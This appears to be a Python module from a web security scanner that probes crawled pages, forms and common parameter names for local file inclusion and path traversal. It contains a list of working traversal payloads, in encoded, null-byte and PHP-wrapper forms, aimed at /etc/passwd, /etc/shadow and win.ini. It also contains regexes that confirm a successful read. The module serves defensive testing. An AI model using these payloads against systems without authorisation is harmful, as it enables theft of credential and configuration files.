"""DAST module: Local File Inclusion / Path Traversal Testing (OWASP A01/A05)."""

import logging
import re
from urllib.parse import parse_qs, urlparse, urlunparse

import httpx

from ..crawler import CrawlResult

logger = logging.getLogger(__name__)

# Payloads targeting common files on Linux and Windows
LFI_PAYLOADS = [
    # Linux
    ("../../../etc/passwd", re.compile(r"root:.*:0:0:", re.I)),
    ("....//....//....//etc/passwd", re.compile(r"root:.*:0:0:", re.I)),
    ("..%2f..%2f..%2fetc%2fpasswd", re.compile(r"root:.*:0:0:", re.I)),
    ("..%252f..%252f..%252fetc%252fpasswd", re.compile(r"root:.*:0:0:", re.I)),
    ("....\\/....\\/....\\/etc/passwd", re.compile(r"root:.*:0:0:", re.I)),
    ("/etc/passwd", re.compile(r"root:.*:0:0:", re.I)),
    ("../../../etc/shadow", re.compile(r"root:.*:\d+:\d+:", re.I)),
    # Windows
    ("..\\..\\..\\windows\\win.ini", re.compile(r"\[fonts\]", re.I)),
    ("....\\....\\....\\windows\\win.ini", re.compile(r"\[fonts\]", re.I)),
    ("..%5c..%5c..%5cwindows%5cwin.ini", re.compile(r"\[fonts\]", re.I)),
    # Null byte (legacy PHP)
    ("../../../etc/passwd%00", re.compile(r"root:.*:0:0:", re.I)),
    ("../../../etc/passwd\x00.jpg", re.compile(r"root:.*:0:0:", re.I)),
    # PHP wrappers
    ("php://filter/convert.base64-encode/resource=index", re.compile(r"^[A-Za-z0-9+/=]{40,}", re.M)),
    ("php://filter/convert.base64-encode/resource=../index", re.compile(r"^[A-Za-z0-9+/=]{40,}", re.M)),
]

# Parameters commonly used for file inclusion
FILE_PARAMS = [
    "file", "page", "path", "include", "inc", "dir", "document", "folder",
    "pg", "style", "pdf", "template", "php_path", "doc", "img", "filename",
    "cat", "action", "board", "date", "detail", "download", "lang", "load",
    "name", "navigation", "prefix", "read", "root", "site", "show", "view",
]


def run_lfi(crawl_result: CrawlResult, target_url: str) -> list[dict]:
    """Test for Local File Inclusion and Path Traversal vulnerabilities."""
    findings: list[dict] = []
    found_targets: set[str] = set()

    client = httpx.Client(
        timeout=5.0,
        follow_redirects=True,
        verify=False,
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/120.0.0.0 Safari/537.36",
        },
    )

    try:
        # 1. Test existing URL parameters from crawled pages
        for page in crawl_result.pages[:15]:
            parsed = urlparse(page["url"])
            params = parse_qs(parsed.query)
            if not params:
                continue

            url_base = urlunparse(parsed._replace(query=""))

            for param_name in params:
                sig = f"{url_base}|{param_name}"
                if sig in found_targets:
                    continue

                for payload, pattern in LFI_PAYLOADS:
                    test_params = {k: v[0] for k, v in params.items()}
                    test_params[param_name] = payload

                    try:
                        resp = client.get(url_base, params=test_params)
                    except (httpx.RequestError, httpx.HTTPStatusError):
                        continue

                    if pattern.search(resp.text):
                        found_targets.add(sig)
                        findings.append(_make_finding(
                            page["url"], url_base, param_name, payload,
                            pattern.pattern, resp.text[:200],
                        ))
                        break

        # 2. Test forms with file-related input names
        for form in crawl_result.forms[:20]:
            for inp in form.inputs:
                name = inp.get("name", "")
                if not name:
                    continue

                name_lower = name.lower()
                if not any(fp in name_lower for fp in FILE_PARAMS):
                    continue

                sig = f"{form.action}|{name}"
                if sig in found_targets:
                    continue

                for payload, pattern in LFI_PAYLOADS[:6]:
                    form_data = {}
                    for fi in form.inputs:
                        fi_name = fi.get("name", "")
                        if fi_name:
                            form_data[fi_name] = fi.get("value", "test")
                    form_data[name] = payload

                    try:
                        if form.method == "POST":
                            resp = client.post(form.action, data=form_data)
                        else:
                            resp = client.get(form.action, params=form_data)
                    except (httpx.RequestError, httpx.HTTPStatusError):
                        continue

                    if pattern.search(resp.text):
                        found_targets.add(sig)
                        findings.append(_make_finding(
                            form.url, form.action, name, payload,
                            pattern.pattern, resp.text[:200],
                        ))
                        break

        # 3. Probe common file-inclusion parameters on discovered pages
        #    even if the crawler didn't find them as query params.
        #    Limited to target + 3 pages, top 5 params, 2 payloads to stay fast.
        tested_bases: set[str] = set()
        urls_to_probe = [target_url] + [p["url"] for p in crawl_result.pages[:3]]

        for page_url in urls_to_probe:
            parsed = urlparse(page_url)
            url_base = urlunparse(parsed._replace(query=""))
            if url_base in tested_bases:
                continue
            tested_bases.add(url_base)

            for param_name in FILE_PARAMS[:5]:
                sig = f"{url_base}|{param_name}"
                if sig in found_targets:
                    continue

                for payload, pattern in LFI_PAYLOADS[:2]:
                    try:
                        resp = client.get(url_base, params={param_name: payload})
                    except (httpx.RequestError, httpx.HTTPStatusError):
                        continue

                    if pattern.search(resp.text):
                        found_targets.add(sig)
                        findings.append(_make_finding(
                            page_url, url_base, param_name, payload,
                            pattern.pattern, resp.text[:200],
                        ))
                        break
    finally:
        client.close()

    return findings


def _make_finding(
    page_url: str, action_url: str, param: str, payload: str,
    evidence_pattern: str, response_preview: str,
) -> dict:
    return {
        "tool": "dast_lfi",
        "rule_id": "local-file-inclusion",
        "file_path": action_url,
        "line_start": None,
        "line_end": None,
        "code_snippet": (
            f"Page: {page_url}\n"
            f"Parameter: {param}\n"
            f"Payload: {payload}\n"
            f"Evidence: matched {evidence_pattern}\n\n"
            f"Response preview:\n{response_preview}"
        ),
        "severity": "critical",
        "title": f"Local File Inclusion via '{param}' on {page_url}",
        "description": (
            f"The parameter '{param}' is vulnerable to Local File Inclusion / Path Traversal. "
            f"Payload '{payload}' caused the server to disclose sensitive file contents. "
            "An attacker could read arbitrary files from the server, including configuration files, "
            "source code, and credentials. Use a whitelist of allowed file paths and avoid passing "
            "user input directly to file system operations."
        ),
    }
